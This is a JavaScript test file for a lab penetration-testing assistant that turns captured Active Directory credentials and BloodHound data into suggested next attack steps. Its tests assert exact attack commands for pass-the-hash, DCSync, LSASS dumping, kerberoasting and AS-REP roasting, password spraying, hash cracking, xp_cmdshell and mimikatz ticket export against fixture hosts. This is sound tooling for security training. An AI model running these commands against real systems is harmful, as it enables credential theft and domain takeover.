// Atlas Paths - Next Moves: state reader + rule engine. node --test tests/paths/*.test.js
// Rule tests are titled '<rule id>: ...' (check.py: every rule has one).
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const P = require('../../paths/parser.js');
const Gr = require('../../paths/graph.js');
const S = require('../../paths/state-adapter.js');
const R = require('../../paths/rules.js');
const RULES = JSON.parse(fs.readFileSync(path.join(__dirname, '..', '..', 'paths', 'rules.json'), 'utf8'));
const rule = id => RULES.filter(r => r.id === id);

let G;
test.before(async () => { G = Gr.build(await P.parseZip(fs.readFileSync(path.join(__dirname, '..', 'fixtures', 'paths-ce.zip')))); });

/* lab A: the corp.local fixture's boxes and creds */
const BOXES_A = [
  {name: 'IP 1 - DC01', target: '10.0.0.1', role: 'dc', owned: {user: true, root: false}, ports: [{port: '445', open: true}]},
  {name: 'IP 2 - MS01', target: '192.168.50.11', ifaces: [{ip: '192.168.50.11'}, {ip: '10.0.0.11'}], role: 'member', owned: {user: true, root: true}, ports: [{port: '445', open: true}]},
  {name: 'IP 3 - MS02', target: '10.0.0.12', role: 'member', owned: {}, ports: [{port: '1433', open: true}]}];
const CREDS_A = [
  {user: 'celia.almeda', secret: '31d6cfe0d16ae931b73c59d7e0c089c0', kind: 'ntlm', scope: 'domain', domain: 'CORP', machine: 'IP 2 - MS01'},
  {user: 'sql_svc', secret: 'Summer2026!', kind: 'password', scope: 'domain', domain: 'CORP', machine: 'IP 2 - MS01',
    probes: [{host: '10.0.0.12', proto: 'mssql', result: 'login', src: 'nxc_plus import'}, {host: 'MS02', proto: 'mssql', result: 'admin', src: 'nxc_plus import'}]},
  {user: 'Administrator', secret: 'aad3b435b51404eeaad3b435b51404ee', kind: 'ntlm', scope: 'local', machine: 'IP 2 - MS01'},
  {user: 'web_svc', secret: '$DCC2$10240#web_svc#abc', kind: 'dcc2', scope: 'domain', domain: 'CORP',
    probes: [{host: 'MS02', proto: 'mssql', result: 'login'}]}];        // crack-only: cannot have logged in - ignored

test('state reader: probes from every source, boxes found by name, any IP, or hostname word', () => {
  const s = S.build({G, boxes: BOXES_A, creds: [
    ...CREDS_A,
    {user: 'joe.helpdesk', secret: 'Pw', kind: 'password', scope: 'domain', works: 'IP 3 - MS02', via: 'WinRM 5985, SMB 445'}],
    credVal: {['celia.almeda\u000031d6cfe0d16ae931b73c59d7e0c089c0']: {'IP 1 - DC01': {s: 'valid'}, 'IP 3 - MS02': {s: 'invalid'}}}});
  const by = u => s.creds.find(c => c.user === u);
  assert.deepEqual(by('sql_svc').probes.map(p => [p.box && p.box.name, p.proto, p.result]),
    [['IP 3 - MS02', 'mssql', 'login'], ['IP 3 - MS02', 'mssql', 'admin']], 'by IP and by hostname word');
  assert.deepEqual(by('joe.helpdesk').probes.map(p => [p.box.name, p.proto, p.src]),
    [['IP 3 - MS02', 'winrm', 'Loot "works on"'], ['IP 3 - MS02', 'smb', 'Loot "works on"']]);
  assert.deepEqual(by('celia.almeda').probes.map(p => [p.box.name, p.proto, p.result]), [['IP 1 - DC01', 'any', 'login'], ['IP 3 - MS02', 'any', 'fail']]);
  assert.equal(s.boxFor('10.0.0.11').name, 'IP 2 - MS01', 'a second interface IP');
  assert.equal(by('web_svc').usable, false);
  assert.equal(by('celia.almeda').hash, true);
  assert.equal(G.label(by('celia.almeda').node), 'celia.almeda');
  assert.equal(s.boxes[1].proof, true);
  assert.equal(s.sessions, 2);
});

test('mssql-login-to-xp-cmdshell: one suggestion per cred and box, admin beats login, crack-only never fires', () => {
  const s = S.build({G, boxes: BOXES_A, creds: CREDS_A});
  const out = R.evaluate(rule('mssql-login-to-xp-cmdshell'), s);
  assert.equal(out.length, 1);
  const x = out[0];
  assert.equal(x.confidence, 'high');
  assert.equal(x.text, "sql_svc is admin on MSSQL at IP 3 - MS02 (Pwn3d!) - xp_cmdshell works, and the service account's SeImpersonatePrivilege is likely SYSTEM through a Potato.");
  assert.equal(x.command, "impacket-mssqlclient '<DOMAIN>'/'<USER>':'<PASS>'@10.0.0.12 -windows-auth");
  assert.equal(x.why, 'sql_svc shows admin (Pwn3d!) on MSSQL at IP 3 - MS02 (10.0.0.12) - from nxc_plus import');
  assert.equal(x.cardId, 'v6-exp-mssql');
  assert.equal(x.cred.user, 'sql_svc', 'the cred travels on for <USER>/<PASS> substitution');
  assert.equal(x.key, 'mssql-login-to-xp-cmdshell|sql_svc|IP 3 - MS02|mssql');
});

test('mssql-login-to-xp-cmdshell: a local account gets ./ and no MSSQL login means no suggestion', () => {
  const s = S.build({G, boxes: BOXES_A, creds: [{user: 'sa_local', secret: 'x', kind: 'password', scope: 'local', probes: [{host: 'IP 3 - MS02', proto: 'MSSQL 1433', result: 'login'}]}]});
  const lead = R.evaluate(rule('mssql-login-to-xp-cmdshell'), s)[0];
  assert.equal(lead.command, "impacket-mssqlclient ./'<USER>':'<PASS>'@10.0.0.12 -windows-auth");
  assert.equal(lead.confidence, 'med', 'a login alone does not prove sysadmin');
  assert.equal(R.evaluate(rule('mssql-login-to-xp-cmdshell'), S.build({G, boxes: BOXES_A, creds: [CREDS_A[0]]})).length, 0);
});

test('exam-agnostic: another lab\'s state fires the same rule with that lab\'s own values', () => {
  const boxesB = [{name: 'Box C - SQL01', target: '172.16.9.30', role: 'member', owned: {}, ports: []}];
  const credsB = [{user: 'svc_reports', secret: 'Autumn99', kind: 'password', scope: 'domain', domain: 'ACME',
    probes: [{host: 'SQL01', proto: 'mssql', result: 'login', src: 'nxc_plus import'}]}];
  const out = R.evaluate(rule('mssql-login-to-xp-cmdshell'), S.build({G: null, boxes: boxesB, creds: credsB}));
  assert.equal(out.length, 1);
  assert.equal(out[0].command, "impacket-mssqlclient '<DOMAIN>'/'<USER>':'<PASS>'@172.16.9.30 -windows-auth");
  assert.equal(out[0].text, 'svc_reports can authenticate to MSSQL on Box C - SQL01. Check whether this login is sysadmin before attempting xp_cmdshell.');
  for (const s of ['corp', 'celia', 'sql_svc', 'ms02', '10.0.0']) assert.ok(!JSON.stringify(out).toLowerCase().includes(s), s);
});

test('engine: unknown tokens stay visible, require gates, ranking is high -> med -> low then file order', () => {
  const s = S.build({G: null, boxes: [], creds: []});
  assert.equal(R.fill('a {nope} b', {}, s), 'a {nope} b');
  const rules = [{id: 'x', confidence: 'med', match: 'credProbe', require: {graph: true}}];
  assert.equal(R.evaluate(rules, s).length, 0, 'require graph without a graph');
});

/* Speed checks: one untimed warm-up run (the first, cold run pays for JIT
   compilation), then the fastest of three timed runs, so a busy CPU that
   pauses one run mid-way does not fail the test. */
function bestOf3(fn) {
  let out = fn(), ms = Infinity;
  for (let i = 0; i < 3; i++) {
    const t0 = process.hrtime.bigint();
    out = fn();
    ms = Math.min(ms, Number(process.hrtime.bigint() - t0) / 1e6);
  }
  return {out, ms};
}

test('performance: the rules against 500 Loot creds with probes in well under 50 ms', () => {
  const creds = Array.from({length: 500}, (_, i) => ({user: 'u' + i, secret: 'p' + i, kind: 'password', scope: 'domain',
    probes: [{host: 'IP 3 - MS02', proto: 'mssql', result: i % 7 ? 'login' : 'admin'}, {host: '10.0.0.1', proto: 'smb', result: 'login'}]}));
  const {out, ms} = bestOf3(() => R.evaluate(RULES, S.build({G, boxes: BOXES_A, creds})));
  assert.equal(out.filter(x => x.id === 'mssql-login-to-xp-cmdshell').length, 500);
  assert.ok(ms < 50, ms.toFixed(1) + ' ms');
});

// ── the full rule set ────────────────────────────────────────────────────────
const JSZip = require('../../vendor/jszip.min.js');
const fires = (st, id) => R.evaluate(rule(id), st);
const stateFor = (creds, opts) => {
  opts = opts || {};
  const g = opts.G === undefined ? G : opts.G, boxes = opts.boxes || BOXES_A;
  return S.build({G: g, boxes, creds, credVal: opts.credVal, owned: g ? g.owned({creds, boxes, manual: opts.manual}).set : null});
};
const pw = (user, extra) => Object.assign({user, secret: 'Pw-' + user, kind: 'password', scope: 'domain', domain: 'CORP', machine: 'IP 1 - DC01'}, extra || {});
let G0;   // the same lab collected without sessions
test.before(async () => {
  const z = await JSZip.loadAsync(fs.readFileSync(path.join(__dirname, '..', 'fixtures', 'paths-ce.zip')));
  const files = {};
  for (const n of Object.keys(z.files)) {
    const d = JSON.parse((await z.files[n].async('string')).replace(/^\uFEFF/, ''));
    if (d.meta.type === 'computers') for (const c of d.data) c.Sessions = {Collected: true, Results: []};
    files[n] = d;
  }
  G0 = Gr.build(P.parseFiles(files));
});

/* the golden state: exactly 8 rules fire, output checked character for character */
const GOLDEN_CREDS = [
  {user: 'celia.almeda', secret: '31d6cfe0d16ae931b73c59d7e0c089c0', kind: 'ntlm', scope: 'domain', domain: 'CORP', machine: 'IP 1 - DC01',
    probes: [{host: 'IP 3 - MS02', proto: 'mssql', result: 'login', src: 'nxc_plus import'}]}];
const GOLDEN_VAL = {['celia.almeda\u000031d6cfe0d16ae931b73c59d7e0c089c0']: {'IP 1 - DC01': {s: 'valid'}, 'IP 2 - MS01': {s: 'invalid'}}};
const GOLDEN = [
  ['path-to-DA-exists', 'You have a path to Domain Admin in 4 hops: celia.almeda -MemberOf-> IT SUPPORT@CORP.LOCAL -AdminTo-> ms01$ -HasSession-> administrator -MemberOf-> DOMAIN ADMINS@CORP.LOCAL. Follow it step by step on the Paths tab.',
    "impacket-psexec -hashes :31d6cfe0d16ae931b73c59d7e0c089c0 'corp.local'/'celia.almeda'@192.168.50.11"],
  ['bh-edge-ReadLAPSPassword', 'celia.almeda is Owned and can read the LAPS password of ms02$ - that is its local Administrator.',
    "nxc ldap 10.0.0.1 -u 'celia.almeda' -H '31d6cfe0d16ae931b73c59d7e0c089c0' -d corp.local -M laps"],
  ['mssql-login-to-xp-cmdshell', 'celia.almeda can authenticate to MSSQL on IP 3 - MS02. Check whether this login is sysadmin before attempting xp_cmdshell.',
    "impacket-mssqlclient '<DOMAIN>'/'<USER>':'<PASS>'@10.0.0.12 -windows-auth"],
  ['admin-no-dump-yet', 'You are admin on IP 2 - MS01 but Loot has nothing from it yet - dump SAM, LSA and LSASS before moving on.',
    "nxc smb 192.168.50.11 -u '<USER>' -p '<PASS>' -d '<DOMAIN>' -M lsassy"],
  ['ntlm-hash-smb-pth', "Loot has celia.almeda's NT hash - test SMB on 3 assigned target(s) after checking reachability. Local hashes target member hosts only; (Pwn3d!) reports local admin access.",
    "nxc smb 10.0.0.1 192.168.50.11 10.0.0.12 -u '<USER>' -p '<PASS>' -d '<DOMAIN>' --continue-on-success"],
  ['pwdnotreqd-blank-spray', 'PASSWD_NOTREQD is set on 1 account(s) (joe.helpdesk) - try each with an empty password. The flag allows a blank one, it does not prove it.',
    "nxc smb $DC_IP -u users_domain.txt -p '' -d '<DOMAIN>' --continue-on-success"],
  ['asrep-roastable', 'Pre-authentication is off for 1 account(s) (mary.williams) - roast them, no credential needed.',
    "impacket-GetNPUsers '<DOMAIN>'/ -dc-ip $DC_IP -usersfile users_domain.txt -no-pass -format hashcat -outputfile asrep.txt"],
  ['kerberoast-available', '2 kerberoastable account(s) not cracked yet (web_svc, sql_svc) - any domain cred can request their tickets.',
    "dctime $DC_IP impacket-GetUserSPNs '<DOMAIN>'/'<USER>':'<PASS>' -dc-ip $DC_IP -request -outputfile kerberoast.txt"],
];
test('golden state: exactly 8 rules fire, every line checked', () => {
  const out = R.evaluate(RULES, stateFor(GOLDEN_CREDS, {credVal: GOLDEN_VAL}));
  assert.deepEqual(out.map(x => [x.id, x.text, x.command]), GOLDEN);
  assert.equal(new Set(out.map(x => x.id)).size, 8);
});

/* the one line a HIGH suggestion shows in the card tabs' loose-ends strip */
test('golden state: each HIGH rule has its short line, filled from this state', () => {
  const out = R.evaluate(RULES, stateFor(GOLDEN_CREDS, {credVal: GOLDEN_VAL}));
  assert.deepEqual(out.filter(x => x.confidence === 'high').map(x => [x.id, x.short]), [
    ['path-to-DA-exists', 'celia.almeda → Domain Admin in 4 hops'],
    ['bh-edge-ReadLAPSPassword', 'celia.almeda → LAPS password of ms02$']]);
  assert.ok(out.filter(x => x.confidence !== 'high').every(x => x.short === ''), 'MEDIUM and LOW carry no short line');
  for (const r of RULES.filter(x => x.confidence === 'high')) assert.ok(r.short && !/\{(?!node|to|cred\.user|target\.name|edge\.kind|hops\.label|pivot\.subnet)[a-z.]+\}/.test(r.short), r.id + ': short uses only name tokens');
});

/* lab B: the same lab with every name, domain, SID and hash changed */
function labB(parsed) {
  let j = JSON.stringify(parsed);
  for (const [a, b] of [['S-1-5-21-1111111111-2222222222-3333333333', 'S-1-5-21-4444444444-5555555555-6666666666'],
    ['CORP.LOCAL', 'ACME.TEST'], ['corp.local', 'acme.test'], ['CELIA.ALMEDA', 'ANN.LEE'], ['celia.almeda', 'ann.lee'],
    ['JOE.HELPDESK', 'BOB.IT'], ['joe.helpdesk', 'bob.it'], ['MARY.WILLIAMS', 'ZOE.KIM'], ['mary.williams', 'zoe.kim'],
    ['WEB_SVC', 'WWW_APP'], ['web_svc', 'www_app'], ['SQL_SVC', 'DB_APP'], ['sql_svc', 'db_app'],
    ['MS01', 'WEB01'], ['ms01', 'web01'], ['MS02', 'DB01'], ['ms02', 'db01'], ['DC01', 'PDC'], ['dc01', 'pdc'],
    ['IT SUPPORT', 'DESKTOP TEAM']]) j = j.split(a).join(b);
  return JSON.parse(j);
}
test('exam-agnostic: lab B fires the same 8 rules with only lab B\'s own values', async () => {
  const parsedA = await P.parseZip(fs.readFileSync(path.join(__dirname, '..', 'fixtures', 'paths-ce.zip')));
  const GB = Gr.build(labB(parsedA));
  const boxesB = [
    {name: 'Box 1 - PDC', target: '172.20.1.10', role: 'dc', owned: {user: true}, ports: [{port: '445', open: true}]},
    {name: 'Box 2 - WEB01', target: '172.20.1.21', role: 'member', owned: {user: true, root: true}, ports: [{port: '445', open: true}]},
    {name: 'Box 3 - DB01', target: '172.20.1.22', role: 'member', owned: {}, ports: [{port: '1433', open: true}]}];
  const credsB = [{user: 'ann.lee', secret: 'c0ffeec0ffeec0ffeec0ffeec0ffee00', kind: 'ntlm', scope: 'domain', domain: 'ACME', machine: 'Box 1 - PDC',
    probes: [{host: 'DB01', proto: 'mssql', result: 'login', src: 'nxc_plus import'}]}];
  const valB = {['ann.lee\u0000c0ffeec0ffeec0ffeec0ffeec0ffee00']: {'Box 1 - PDC': {s: 'valid'}, 'Box 2 - WEB01': {s: 'invalid'}}};
  const out = R.evaluate(RULES, stateFor(credsB, {G: GB, boxes: boxesB, credVal: valB}));
  assert.deepEqual(out.map(x => x.id), GOLDEN.map(g => g[0]), 'the same rules fire');
  const all = JSON.stringify(out.map(x => [x.text, x.short, x.command, x.why]));
  for (const a of ['corp', 'celia', 'joe.helpdesk', 'mary', 'web_svc', 'sql_svc', 'ms01', 'ms02', 'dc01', '10.0.0.', '192.168.', '31d6cfe0'])
    assert.ok(!all.toLowerCase().includes(a), 'lab A leaked: ' + a);
  for (const b of ['ann.lee', 'web01$', 'db01$', '172.20.1.22', 'Box 2 - WEB01', 'c0ffeec0ffee', 'acme.test']) assert.ok(all.includes(b), 'lab B value missing: ' + b);
});

// one test per rule, titled with its id - check.py fails a rule without one
test('dcsync-owned: an Owned account holding the replication rights; not without them', () => {
  const x = fires(stateFor([pw('svc_adsync')]), 'dcsync-owned');
  assert.equal(x.length, 1);
  assert.equal(x[0].command, "impacket-secretsdump 'corp.local'/'svc_adsync':'Pw-svc_adsync'@10.0.0.1 -just-dc-user administrator");
  assert.equal(fires(stateFor([pw('mary.williams')]), 'dcsync-owned').length, 0);
});
test('path-to-DA-exists: the shortest Owned path; none when no Owned account reaches DA', () => {
  assert.match(fires(stateFor(GOLDEN_CREDS), 'path-to-DA-exists')[0].why, /4-hop path from celia\.almeda/);
  assert.equal(fires(stateFor([pw('mary.williams')]), 'path-to-DA-exists').length, 0);
});
test('smb-admin-to-psexec: Pwn3d! on SMB only, not a plain SMB login', () => {
  const x = fires(stateFor([pw('joe.helpdesk', {probes: [{host: 'MS01', proto: 'smb', result: 'admin'}]})]), 'smb-admin-to-psexec');
  assert.equal(x[0].command, "impacket-psexec '<DOMAIN>'/'<USER>':'<PASS>'@192.168.50.11");
  assert.equal(fires(stateFor([pw('joe.helpdesk', {probes: [{host: 'MS01', proto: 'smb', result: 'login'}]})]), 'smb-admin-to-psexec').length, 0);
});
test('winrm-login-to-shell: a WinRM login; nothing for a failed one', () => {
  assert.equal(fires(stateFor([pw('joe.helpdesk', {probes: [{host: 'MS02', proto: 'WinRM 5985', result: 'login'}]})]), 'winrm-login-to-shell')[0].command, "evil-winrm -i 10.0.0.12 -u '<USER>' -p '<PASS>'");
  assert.equal(fires(stateFor([pw('joe.helpdesk', {probes: [{host: 'MS02', proto: 'winrm', result: 'fail'}]})]), 'winrm-login-to-shell').length, 0);
});
test('acl-edge-to-high-value: rights over high-value accounts only', () => {
  const x = fires(stateFor([pw('joe.helpdesk')]), 'acl-edge-to-high-value');
  assert.deepEqual(x.map(s => s.text).sort(), [
    'joe.helpdesk is Owned and has ForceChangePassword over backup_svc, a high-value account - take it over.',
    'joe.helpdesk is Owned and has GenericAll over BACKUP OPERATORS@CORP.LOCAL, a high-value account - take it over.',
    'joe.helpdesk is Owned and has WriteDacl over TIER0 ADMINS@CORP.LOCAL, a high-value account - take it over.']);
  assert.ok(x.every(s => s.command.length > 0), 'each carries the Paths step command');
  assert.equal(fires(stateFor(GOLDEN_CREDS), 'acl-edge-to-high-value').length, 0, 'celia only has rights over non-high-value accounts');
});
test('bh-edge-ReadLAPSPassword: an Owned reader; none for an account without the right', () => {
  assert.equal(fires(stateFor(GOLDEN_CREDS), 'bh-edge-ReadLAPSPassword').length, 1);
  assert.equal(fires(stateFor([pw('mary.williams')]), 'bh-edge-ReadLAPSPassword').length, 0);
});
test('bh-edge-ReadGMSAPassword: an Owned reader of a gMSA', () => {
  const x = fires(stateFor([pw('web_svc')]), 'bh-edge-ReadGMSAPassword');
  assert.equal(x[0].command, "nxc ldap 10.0.0.1 -u 'web_svc' -p 'Pw-web_svc' -d corp.local --gmsa");
  assert.equal(fires(stateFor(GOLDEN_CREDS), 'bh-edge-ReadGMSAPassword').length, 0);
});
test('backup-operators-member: Owned and in Backup Operators (-551)', () => {
  assert.match(fires(stateFor([pw('backup_svc')]), 'backup-operators-member')[0].text, /^backup_svc is Owned and in BACKUP OPERATORS@CORP\.LOCAL/);
  assert.equal(fires(stateFor(GOLDEN_CREDS), 'backup-operators-member').length, 0);
});
test('server-operators-member: Owned and nested into Server Operators (-549)', () => {
  assert.match(fires(stateFor([pw('ops.lead')]), 'server-operators-member')[0].text, /^ops\.lead is Owned and in SERVER OPERATORS@CORP\.LOCAL/);
  assert.equal(fires(stateFor(GOLDEN_CREDS), 'server-operators-member').length, 0);
});
test('account-operators-member: Owned and nested into Account Operators (-548)', () => {
  assert.equal(fires(stateFor([pw('ops.lead')]), 'account-operators-member')[0].cardId, 'v3-sa-42b');
  assert.equal(fires(stateFor(GOLDEN_CREDS), 'account-operators-member').length, 0);
});
test('admin-no-dump-yet: proof or SMB admin and nothing looted; MSSQL Pwn3d is not box admin', () => {
  const x = fires(stateFor([pw('joe.helpdesk', {probes: [{host: 'MS02', proto: 'smb', result: 'admin'}]})], {boxes: BOXES_A.map(b => Object.assign({}, b, {owned: {}}))}), 'admin-no-dump-yet');
  assert.equal(x.length, 1);
  assert.equal(x[0].command, "impacket-secretsdump '<DOMAIN>'/'<USER>':'<PASS>'@10.0.0.12 -outputfile dump");
  assert.equal(fires(stateFor([pw('joe.helpdesk', {probes: [{host: 'MS02', proto: 'mssql', result: 'admin'}]})], {boxes: BOXES_A.map(b => Object.assign({}, b, {owned: {}}))}), 'admin-no-dump-yet').length, 0);
  assert.equal(fires(stateFor([pw('x', {machine: 'IP 2 - MS01'})]), 'admin-no-dump-yet').length, 0, 'MS01 has loot already');
});
test('system-shell-no-sessions: proof captured and a zip with 0 sessions; silent when sessions exist', () => {
  const x = fires(stateFor(GOLDEN_CREDS, {G: G0}), 'system-shell-no-sessions');
  assert.equal(x.length, 1);
  assert.match(x[0].text, /^You own IP 2 - MS01 but the BloodHound import has no sessions/);
  assert.equal(fires(stateFor(GOLDEN_CREDS), 'system-shell-no-sessions').length, 0);
});
test('kerberoast-cracked-to-spray: a cleartext for an SPN account; not for a hash', () => {
  assert.equal(fires(stateFor([pw('sql_svc')]), 'kerberoast-cracked-to-spray')[0].command, "nxc smb 10.0.0.1 192.168.50.11 10.0.0.12 -u '<USER>' -p '<PASS>' -d '<DOMAIN>' --continue-on-success");
  assert.equal(fires(stateFor([pw('sql_svc', {kind: 'ntlm', secret: 'aad3b435b51404eeaad3b435b51404ee'})]), 'kerberoast-cracked-to-spray').length, 0);
});
test('dcc2-on-path: a DCC2 for an account with a path to DA; not without the path', () => {
  const x = fires(stateFor([{user: 'web_svc', secret: '$DCC2$10240#web_svc#5f1c', kind: 'dcc2', scope: 'domain', domain: 'CORP'}]), 'dcc2-on-path');
  assert.equal(x[0].command, "echo '$DCC2$10240#web_svc#5f1c' > web_svc.2100.hash && hashcat -m 2100 web_svc.2100.hash /usr/share/wordlists/rockyou.txt");
  assert.equal(x[0].confidence, 'med');
  assert.equal(fires(stateFor([{user: 'mary.williams', secret: '$DCC2$10240#m#1', kind: 'dcc2', scope: 'domain'}]), 'dcc2-on-path').length, 0);
});
test('dcc2-on-path: crack state - exhausted demotes to LOW with no command, cracked drops it, unknown values read as not_attempted', () => {
  const dc = crack => ({user: 'web_svc', secret: '$DCC2$10240#web_svc#5f1c', kind: 'dcc2', scope: 'domain', domain: 'CORP', crack});
  const ex = fires(stateFor([dc('exhausted')]), 'dcc2-on-path');
  assert.equal(ex.length, 1);
  assert.equal(ex[0].confidence, 'low');
  assert.equal(ex[0].command, '');
  assert.match(ex[0].text, /already ran the whole ladder \(rockyou, best66, rockyou-30000\) and did not crack/);
  assert.match(ex[0].text, /not the intended route/);
  assert.match(ex[0].why, /ladder already ran on this hash and exhausted$/);
  assert.equal(fires(stateFor([dc('cracked')]), 'dcc2-on-path').length, 0);
  const odd = fires(stateFor([dc('maybe')]), 'dcc2-on-path');
  assert.equal(odd[0].confidence, 'med');
  assert.equal(S.build({creds: [dc('maybe')]}).creds[0].crack, 'not_attempted');
  assert.equal(S.build({creds: [dc('exhausted')]}).creds[0].crack, 'exhausted');
});
test('ladder: every hashcat line in rules.json uses only the shipped rockyou / best66 / rockyou-30000 rungs', () => {
  for (const r of RULES) for (const m of (r.command || '').matchAll(/-r (\S+)/g))
    assert.ok(['/usr/share/hashcat/rules/best66.rule', '/usr/share/hashcat/rules/rockyou-30000.rule'].includes(m[1]), r.id + ': ' + m[1]);
});
test('ntlm-hash-smb-pth: domain hashes cover assigned hosts; local hashes cover members regardless of scan coverage', () => {
  const local = fires(stateFor([{user: 'Administrator', secret: 'aad3b435b51404eeaad3b435b51404ee', kind: 'ntlm', scope: 'local'}]), 'ntlm-hash-smb-pth')[0];
  assert.match(local.command, /^nxc smb 192\.168\.50\.11 10\.0\.0\.12 /);
  assert.match(local.command, / --local-auth --continue-on-success$/);
  assert.doesNotMatch(local.command, /10\.0\.0\.1 /, 'a local SAM hash does not target the DC');
  assert.equal(fires(stateFor([pw('joe.helpdesk')]), 'ntlm-hash-smb-pth').length, 0);
});
test('pwdnotreqd-blank-spray: needs the graph', () => {
  assert.equal(fires(stateFor(GOLDEN_CREDS), 'pwdnotreqd-blank-spray').length, 1);
  assert.equal(fires(stateFor(GOLDEN_CREDS, {G: null}), 'pwdnotreqd-blank-spray').length, 0);
});
test('asrep-roastable: DONT_REQ_PREAUTH accounts in the graph', () => {
  assert.match(fires(stateFor([]), 'asrep-roastable')[0].text, /\(mary\.williams\)/);
});
test('kerberoast-available: uncracked SPN accounts and a domain cred; cracked ones drop out', () => {
  assert.equal(fires(stateFor([]), 'kerberoast-available').length, 0, 'no domain cred to roast with');
  assert.match(fires(stateFor([pw('sql_svc')]), 'kerberoast-available')[0].text, /^1 kerberoastable account\(s\) not cracked yet \(web_svc\)/);
});
test('cred-lateral-untested: boxes without a recorded attempt; none once all are tried', () => {
  assert.equal(fires(stateFor([pw('joe.helpdesk')]), 'cred-lateral-untested')[0].command, "nxc smb 10.0.0.1 192.168.50.11 10.0.0.12 -u '<USER>' -p '<PASS>' -d '<DOMAIN>' --continue-on-success");
  assert.equal(fires(stateFor(GOLDEN_CREDS, {credVal: GOLDEN_VAL}), 'cred-lateral-untested').length, 0);
});
test('name-sql-mssql-admin-likely: a domain cred named like SQL, to the 1433 boxes', () => {
  assert.equal(fires(stateFor([pw('sql_svc')]), 'name-sql-mssql-admin-likely')[0].command, "nxc mssql 10.0.0.12 -u '<USER>' -p '<PASS>' -d '<DOMAIN>'");
  assert.equal(fires(stateFor([pw('joe.helpdesk')]), 'name-sql-mssql-admin-likely').length, 0);
});
test('name-web-iis-admin-likely: a domain cred named like a web account', () => {
  assert.match(fires(stateFor([pw('web_svc')]), 'name-web-iis-admin-likely')[0].text, /Likely, not proven/);
  assert.equal(fires(stateFor([pw('webmaster', {scope: 'local'})]), 'name-web-iis-admin-likely').length, 0, 'domain creds only');
});
test('name-backup-sebackup-likely: a domain cred named like a backup account', () => {
  assert.equal(fires(stateFor([pw('backup_svc')]), 'name-backup-sebackup-likely').length, 1);
  assert.equal(fires(stateFor([pw('joe.helpdesk')]), 'name-backup-sebackup-likely').length, 0);
});
test('name-svc-generic: svc_ / _svc / ...svc names', () => {
  assert.deepEqual(['svc_adsync', 'sql_svc', 'websvc', 'joe.helpdesk'].map(u => fires(stateFor([pw(u)]), 'name-svc-generic').length), [1, 1, 1, 0]);
});

test('performance: all rules, 500 Loot creds, a ~10k-edge graph, under 50 ms', () => {
  const D = 'S-1-5-21-8-', users = [], groups = [], computers = [];
  for (let i = 0; i < 500; i++) users.push({ObjectIdentifier: D + (2000 + i), PrimaryGroupSID: D + '513', Properties: {name: `U${i}@BIG.LOCAL`, enabled: true, hasspn: i % 40 === 0, asrep: i % 50 === 0},
    Aces: Array.from({length: 12}, (_, j) => ({PrincipalSID: D + (2000 + (i * 7 + j * 31) % 500), PrincipalType: 'User', RightName: ['GenericAll', 'ForceChangePassword', 'WriteDacl', 'Owns'][j % 4]}))});
  for (let i = 0; i < 60; i++) groups.push({ObjectIdentifier: D + (1000 + i), Properties: {name: `G${i}@BIG.LOCAL`},
    Members: Array.from({length: 40}, (_, j) => ({ObjectIdentifier: D + (2000 + (i * 13 + j) % 500), ObjectType: 'User'}))});
  groups.push({ObjectIdentifier: D + '512', Properties: {name: 'DOMAIN ADMINS@BIG.LOCAL'}, Members: [{ObjectIdentifier: D + '2499', ObjectType: 'User'}]});
  for (let i = 0; i < 50; i++) computers.push({ObjectIdentifier: D + (5000 + i), Properties: {name: `C${i}.BIG.LOCAL`},
    LocalGroups: [{ObjectIdentifier: `${D}${5000 + i}-544`, Results: Array.from({length: 10}, (_, j) => ({ObjectIdentifier: D + (1000 + (i + j) % 60), ObjectType: 'Group'}))}],
    Sessions: {Results: Array.from({length: 8}, (_, j) => ({UserSID: D + (2000 + (i * 3 + j) % 500)}))}});
  const g = Gr.build(P.parseFiles({'u_users.json': {meta: {type: 'users', version: 6}, data: users},
    'g_groups.json': {meta: {type: 'groups', version: 6}, data: groups}, 'c_computers.json': {meta: {type: 'computers', version: 6}, data: computers}}));
  const boxes = Array.from({length: 10}, (_, i) => ({name: `C${i}`, target: `10.9.0.${i + 1}`, ports: [{port: '445', open: true}], owned: {root: i < 2}}));
  const creds = Array.from({length: 500}, (_, i) => ({user: 'u' + i, secret: i % 3 ? 'Pw' + i : 'aad3b435b51404eeaad3b435b51404ee', kind: i % 3 ? 'password' : 'ntlm', scope: 'domain',
    probes: [{host: `C${i % 10}`, proto: ['smb', 'winrm', 'mssql'][i % 3], result: i % 5 ? 'login' : 'admin'}]}));
  const st = S.build({G: g, boxes, creds, owned: g.owned({creds, boxes}).set});
  assert.ok(g.edges.length > 9000);
  const {out, ms} = bestOf3(() => R.evaluate(RULES, st));
  assert.ok(out.length > 100, String(out.length));
  assert.ok(ms < 50, ms.toFixed(1) + ' ms');
});

/* 2026-12-16: rules fed by an nxc_plus paste - sessions and pivots on a box.
   The state comes from the nxc_plus fixture through the paste parser, placed on
   the box the way app.js importLoot places it (by hostname word). */
const I = require('../../paths/probe-import.js');
const NXC_FIX = fs.readFileSync(path.join(__dirname, '..', 'fixtures', 'nxcplus-loot.txt'), 'utf8');
function boxesFromPaste() {
  const L = I.parse(NXC_FIX, 'paste').loot;
  const boxes = [{name: 'IP 1 - DC01', target: '10.10.50.140', role: 'dc', ports: []},
    {name: 'IP 2 - MS01', target: '192.168.50.141', role: 'member', ports: []}];
  const on = h => boxes.find(b => b.name.toLowerCase().split(/[^a-z0-9-]+/).includes(String(h).toLowerCase()));
  for (const x of L.sessions) { const b = on(x.host); (b.sessions = b.sessions || []).push(x); }
  for (const p of L.pivots) { const b = on(p.host); (b.pivots = b.pivots || []).push({subnet: p.subnet, via: p.via}); }
  return boxes;
}

test('session-on-box-ptt: a domain user logged on to a box (nxcplus-loot fixture), not the machine account or a local logon', () => {
  const s = S.build({boxes: boxesFromPaste(), creds: []});
  const out = R.evaluate(rule('session-on-box-ptt'), s);
  assert.equal(out.length, 1, 'celia only: MS01$ is the machine account, MS01\\Mary.Williams a local logon');
  assert.equal(out[0].text, 'Session on IP 2 - MS01: OSCP\\celia.almeda is logged in with Kerberos TGT in LSASS - try Pass-the-Ticket with sekurlsa::tickets /export after you own the box.');
  assert.equal(out[0].command, '.\\mimikatz.exe "privilege::debug" "sekurlsa::tickets /export" "exit"');
  assert.equal(out[0].confidence, 'med');
  assert.equal(R.evaluate(rule('session-on-box-ptt'), S.build({boxes: BOXES_A, creds: []})).length, 0, 'no sessions recorded, nothing');
});

